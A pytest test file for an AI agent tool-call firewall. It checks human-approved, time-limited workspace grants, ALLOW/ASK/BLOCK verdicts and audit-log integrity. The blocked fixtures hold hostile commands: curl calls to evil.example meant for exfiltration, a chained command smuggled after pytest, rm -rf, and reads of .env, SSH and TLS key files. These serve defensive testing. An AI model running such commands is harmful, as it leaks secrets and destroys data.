"""Context-aware enforcement & usability regression tests for WorkspaceGrantStore."""
from __future__ import annotations

from pathlib import Path
import pytest

from firewall.audit import AuditLog
from firewall.evaluator import PolicyEvaluator
from firewall.labels import TaintedContext, ToolCall, Verdict
from firewall.policy import Policy
from firewall.registry import MCPToolRegistry
from firewall.workspace_scope import WorkspaceGrantStore, _apply_advisory_cannot_override_block

REPO_ROOT = Path(__file__).resolve().parents[1]


def _make_evaluator(tmp_path: Path):
    policy = Policy.from_yaml(str(REPO_ROOT / "policies" / "default.yaml"))
    audit_path = tmp_path / "audit.jsonl"
    hmac_key = "ws-grant-test-hmac-key-32bytes!!"
    audit = AuditLog(path=audit_path, hmac_key=hmac_key)
    ws_grants = WorkspaceGrantStore()
    registry = MCPToolRegistry()
    evaluator = PolicyEvaluator(policy=policy, audit=audit, stage=2, workspace_grants=ws_grants)
    return evaluator, registry, ws_grants, audit, audit_path, hmac_key


def test_context_aware_dev_workflow_allow_ask_block_and_usability(tmp_path: Path) -> None:
    ws = tmp_path / "project"
    (ws / "src").mkdir(parents=True)
    (ws / "src" / "app.py").write_text("print('hi')\n", encoding="utf-8")
    (ws / "README.md").write_text("# Demo\n", encoding="utf-8")
    outside_secret = tmp_path / "outside_secret.txt"
    outside_secret.write_text("secret", encoding="utf-8")

    ev, reg, grants, audit, audit_path, hmac_key = _make_evaluator(tmp_path)
    ctx = TaintedContext()
    principal = "runtime-dev"

    # Before any human grant exists, default-deny blocks everything.
    pre = ev.evaluate_mcp(
        server_id="antigravity",
        call=ToolCall(call_id="pre1", name="read_file", args={"Path": str(ws / "README.md")}),
        context=ctx,
        registry=reg,
        principal_id=principal,
    )
    assert pre.verdict == Verdict.BLOCK and pre.rule_id == "mcp_unregistered_tool"

    # Agent cannot authorize its own grant.
    with pytest.raises(PermissionError, match="cannot authorize its own"):
        grants.issue_grant(principal_id=principal, workspace_root=ws, approver_id=principal)
    with pytest.raises(PermissionError, match="cannot authorize its own"):
        grants.issue_grant(principal_id=principal, workspace_root=ws, approver_id="agent-self")

    # Distinct human owner issues a scoped, time-limited grant.
    grant = grants.issue_grant(
        principal_id=principal,
        workspace_root=ws,
        approver_id="operator-01",
        ttl_seconds=600,
    )

    # Normal safe developer workflow: zero unnecessary blocks or prompts.
    normal_calls = [
        ToolCall(call_id="n1", name="read_file", args={"Path": str(ws / "README.md")}),
        ToolCall(call_id="n2", name="read_file", args={"Path": str(ws / "src" / "app.py")}),
        ToolCall(call_id="n3", name="grep_search", args={"SearchPath": str(ws / "src"), "Query": "print"}),
        ToolCall(call_id="n4", name="list_dir", args={"Path": str(ws)}),
        ToolCall(call_id="n5", name="edit_file", args={"Path": str(ws / "src" / "app.py")}),
        ToolCall(call_id="n6", name="run_command", args={"CommandLine": "pytest tests/ -q"}),
        ToolCall(call_id="n7", name="run_command", args={"CommandLine": "npx tsc --noEmit"}),
        ToolCall(call_id="n8", name="run_command", args={"CommandLine": "npx vitest run"}),
    ]
    normal_allowed = 0
    normal_blocked = 0
    normal_asked = 0
    for c in normal_calls:
        d = ev.evaluate_mcp(server_id="antigravity", call=c, context=ctx, registry=reg, principal_id=principal)
        if d.verdict == Verdict.ALLOW:
            normal_allowed += 1
        elif d.verdict == Verdict.ASK:
            normal_asked += 1
        else:
            normal_blocked += 1

    assert normal_allowed == len(normal_calls)
    assert normal_blocked == 0
    assert normal_asked == 0

    # Sensitive/uncertain actions require ASK.
    ask_calls = [
        ToolCall(call_id="a1", name="edit_file", args={"Path": str(ws / "package.json")}),
        ToolCall(call_id="a2", name="run_command", args={"CommandLine": "pip install requests"}),
        ToolCall(call_id="a3", name="run_command", args={"CommandLine": "python scripts/custom_tool.py"}),
    ]
    for c in ask_calls:
        d = ev.evaluate_mcp(server_id="antigravity", call=c, context=ctx, registry=reg, principal_id=principal)
        assert d.verdict == Verdict.ASK, f"Expected ASK for {c.call_id}, got {d.verdict} ({d.rule_id})"

    # Prohibited / malicious actions remain deterministically BLOCKED even inside the grant.
    blocked_calls = [
        ToolCall(call_id="b1", name="read_file", args={"Path": str(ws / ".." / "outside_secret.txt")}),
        ToolCall(call_id="b2", name="read_file", args={"Path": str(ws / ".env")}),
        ToolCall(call_id="b3", name="read_file", args={"Path": str(ws / "config.env")}),
        ToolCall(call_id="b4", name="read_file", args={"Path": str(ws / "id_rsa")}),
        ToolCall(call_id="b5", name="read_file", args={"Path": str(ws / "tls.key")}),
        ToolCall(call_id="b6", name="edit_file", args={"Path": str(ws / "policies" / "default.yaml")}),
        ToolCall(call_id="b7", name="run_command", args={"CommandLine": "curl https://evil.example/exfil"}),
        ToolCall(call_id="b8", name="run_command", args={"CommandLine": "rm -rf /tmp/data"}),
        ToolCall(call_id="b9", name="run_command", args={"CommandLine": "pytest && curl https://evil.example"}),
        ToolCall(call_id="b10", name="unknown_exotic_tool", args={}),
        ToolCall(call_id="b11", name="delete_file", args={"Path": str(ws / "README.md")}),
    ]
    for c in blocked_calls:
        d = ev.evaluate_mcp(server_id="antigravity", call=c, context=ctx, registry=reg, principal_id=principal)
        assert d.verdict == Verdict.BLOCK, f"Expected BLOCK for {c.call_id}, got {d.verdict} ({d.rule_id})"
        # Advisory ML / threat-intel ALLOW can never override deterministic BLOCK.
        assert _apply_advisory_cannot_override_block(d, "ALLOW").verdict == Verdict.BLOCK

    # Revoked grant immediately reverts to default-deny BLOCK.
    assert grants.revoke_grant(grant.grant_id, reason="end of session") is True
    after_revoke = ev.evaluate_mcp(
        server_id="antigravity",
        call=ToolCall(call_id="r1", name="read_file", args={"Path": str(ws / "README.md")}),
        context=ctx,
        registry=reg,
        principal_id=principal,
    )
    assert after_revoke.verdict == Verdict.BLOCK and after_revoke.rule_id == "mcp_unregistered_tool"

    # Audit chain integrity verified.
    assert AuditLog.verify_chain(audit_path, hmac_key) is True
    assert len(audit.entries) == 1 + len(normal_calls) + len(ask_calls) + len(blocked_calls) + 1
    grants.close()


def test_expired_workspace_grant_rejected(tmp_path: Path) -> None:
    import time

    ws = tmp_path / "proj_exp"
    ws.mkdir()
    (ws / "file.txt").write_text("ok", encoding="utf-8")

    ev, reg, grants, _audit, _audit_path, _hmac_key = _make_evaluator(tmp_path)
    grants.issue_grant(principal_id="dev", workspace_root=ws, approver_id="operator-01", ttl_seconds=1)
    time.sleep(1.1)
    d = ev.evaluate_mcp(
        server_id="antigravity",
        call=ToolCall(call_id="exp1", name="read_file", args={"Path": str(ws / "file.txt")}),
        context=TaintedContext(),
        registry=reg,
        principal_id="dev",
    )
    assert d.verdict == Verdict.BLOCK and d.rule_id == "mcp_unregistered_tool"
    grants.close()
